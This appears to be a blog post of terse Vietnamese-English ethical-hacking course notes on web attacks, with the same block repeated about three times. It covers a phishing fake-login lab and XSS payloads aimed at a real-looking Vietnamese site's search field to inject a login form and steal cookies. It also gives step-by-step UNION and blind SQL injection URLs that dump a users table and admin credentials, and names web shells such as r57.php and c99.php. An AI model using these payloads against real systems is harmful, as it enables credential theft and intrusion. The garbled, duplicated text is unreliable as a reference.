---
title: "SQL Injection"
date: 2020-06-19
category: "CEH"
excerpt: "2. Client script: javascript"
cover: "/images/sql-injecton-2019-10-10_162148.png"
draft: false
---WEB APPLICATION

- Web application:

1. Tags
2. Client script: javascript  
    alert  
    document.body.innerHTML  
    alert(document.cookie)  
    location.href  
    …  
    3.Form

Lab: fake login (PHISHING)

B1. Luu trang goc  
index.htm

B2. Sua trang index.htm:  
  
B3. Tao trang: xuli.php (CD\\module 8) B4. Tao file: luu.txt  
PHISHING Cross Site Scripting (XSS):  
Test:  
<img src=javascript:alert(123) Cong dung: Phishing Cach 1:  
https://xuatkhaulaodong.com.vn/search.php?keyword= Cach 2:  
https://xuatkhaulaodong.com.vn/search.php?keyword= a.js:  
document.body.innerHTML="LOGIN  
Username:  
Password:  
"; Cong dung 2: Cookie (session) https://xuatkhaulaodong.com.vn/search.php?keyword= xuli1.php SQL injection:  
Test: ' Cach 1: UNION B1. Tim so column? column show?  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,4,5,6,7-- 
\====> 4, 5 B2. Xem DS table  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,table\_name,5,6,7  
from information\_schema.columns-- http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,table\_name,5,6,7  
from information\_schema.columns where table\_name not in ()-- B3. Xem DS column cua 1 table (VD: tbl\_users)  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,column\_name,5,6,7  
from information\_schema.columns where table\_name='tbl\_users'-- http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,column\_name,5,6,7  
from information\_schema.columns where table\_name='tbl\_users' and column\_name not in ('')-- ===> tbl\_users: Passlen, Password, STT, UserID, UserName B4. Xem thong tin:  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union  
select 1,2,3,UserName%2b'/'%2bPassword,5,6,7 from tbl\_users-- `==> admin/admin` TH1: FOLDER http://abc.com/ADMIN/  
TH2: FILE http://abc.com/LOGIN.PHP  
TH3: PORT http://abc.com:9000 Cach 2: Blind SQL  
http://192.168.16.101/news.asp?nid=NC02' and 98=ascii(lower(substring((select top 1 table\_name from information\_schema.columns),2,1)))-- substring(s,x,y)  
upper()  
lower()  
ascii() Download:  
http://abc.com/download.php?file=097046100111099.doc Upload  
Upload shellcode (Web application shell)  
PHP: r57.php  
c99.php  
ASP.NET kshell.aspx  
… Encode Shellcode:  
ASCII -> BASE64 `010000 010100 001001 000011 -> QUJD A B C` RFI/LFI (Remote/Local File Inclusion)  
http://abc.com/?id=sanpham  
Whitelist Cross Site Request forgery (CSRF)  
http://abc.com/user.php?id=01&token=xxxxxxx

- Web application:

1. Tags
2. Client script: javascript  
    alert  
    document.body.innerHTML  
    alert(document.cookie)  
    location.href  
    …  
    3.Form

Lab: fake login (PHISHING)

B1. Luu trang goc  
index.htm

B2. Sua trang index.htm:  
  
B3. Tao trang: xuli.php (CD\\module 8) B4. Tao file: luu.txt  
PHISHING Cross Site Scripting (XSS):  
Test:  
<img src=javascript:alert(123) Cong dung: Phishing Cach 1:  
https://xuatkhaulaodong.com.vn/search.php?keyword= Cach 2:  
https://xuatkhaulaodong.com.vn/search.php?keyword= a.js:  
document.body.innerHTML="LOGIN  
Username:  
Password:  
"; Cong dung 2: Cookie (session) https://xuatkhaulaodong.com.vn/search.php?keyword= xuli1.php SQL injection:  
Test: ' Cach 1: UNION B1. Tim so column? column show?  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,4,5,6,7-- 
\====> 4, 5 B2. Xem DS table  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,table\_name,5,6,7  
from information\_schema.columns-- http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,table\_name,5,6,7  
from information\_schema.columns where table\_name not in ()-- B3. Xem DS column cua 1 table (VD: tbl\_users)  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,column\_name,5,6,7  
from information\_schema.columns where table\_name='tbl\_users'-- http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,column\_name,5,6,7  
from information\_schema.columns where table\_name='tbl\_users' and column\_name not in ('')-- ===> tbl\_users: Passlen, Password, STT, UserID, UserName B4. Xem thong tin:  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union  
select 1,2,3,UserName%2b'/'%2bPassword,5,6,7 from tbl\_users-- `==> admin/admin` TH1: FOLDER http://abc.com/ADMIN/  
TH2: FILE http://abc.com/LOGIN.PHP  
TH3: PORT http://abc.com:9000 Cach 2: Blind SQL  
http://192.168.16.101/news.asp?nid=NC02' and 98=ascii(lower(substring((select top 1 table\_name from information\_schema.columns),2,1)))-- substring(s,x,y)  
upper()  
lower()  
ascii()

WEB APPLICATION

- Web application:

1. Tags
2. Client script: javascript  
    alert  
    document.body.innerHTML  
    alert(document.cookie)  
    location.href  
    …  
    3.Form

Lab: fake login (PHISHING)

B1. Luu trang goc  
index.htm

B2. Sua trang index.htm:  
  
B3. Tao trang: xuli.php (CD\\module 8) B4. Tao file: luu.txt  
PHISHING Cross Site Scripting (XSS):  
Test:  
<img src=javascript:alert(123) Cong dung: Phishing Cach 1:  
https://xuatkhaulaodong.com.vn/search.php?keyword= Cach 2:  
https://xuatkhaulaodong.com.vn/search.php?keyword= a.js:  
document.body.innerHTML="LOGIN  
Username:  
Password:  
"; Cong dung 2: Cookie (session) https://xuatkhaulaodong.com.vn/search.php?keyword= xuli1.php SQL injection:  
Test: ' Cach 1: UNION B1. Tim so column? column show?  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,4,5,6,7-- 
\====> 4, 5 B2. Xem DS table  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,table\_name,5,6,7  
from information\_schema.columns-- http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,table\_name,5,6,7  
from information\_schema.columns where table\_name not in ()-- B3. Xem DS column cua 1 table (VD: tbl\_users)  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,column\_name,5,6,7  
from information\_schema.columns where table\_name='tbl\_users'-- http://192.168.16.101/news.asp?nid=NC02' and 1=0 union select 1,2,3,column\_name,5,6,7  
from information\_schema.columns where table\_name='tbl\_users' and column\_name not in ('')-- ===> tbl\_users: Passlen, Password, STT, UserID, UserName B4. Xem thong tin:  
http://192.168.16.101/news.asp?nid=NC02' and 1=0 union  
select 1,2,3,UserName%2b'/'%2bPassword,5,6,7 from tbl\_users-- `==> admin/admin` TH1: FOLDER http://abc.com/ADMIN/  
TH2: FILE http://abc.com/LOGIN.PHP  
TH3: PORT http://abc.com:9000 Cach 2: Blind SQL  
http://192.168.16.101/news.asp?nid=NC02' and 98=ascii(lower(substring((select top 1 table\_name from information\_schema.columns),2,1)))-- substring(s,x,y)  
upper()  
lower()  
ascii()
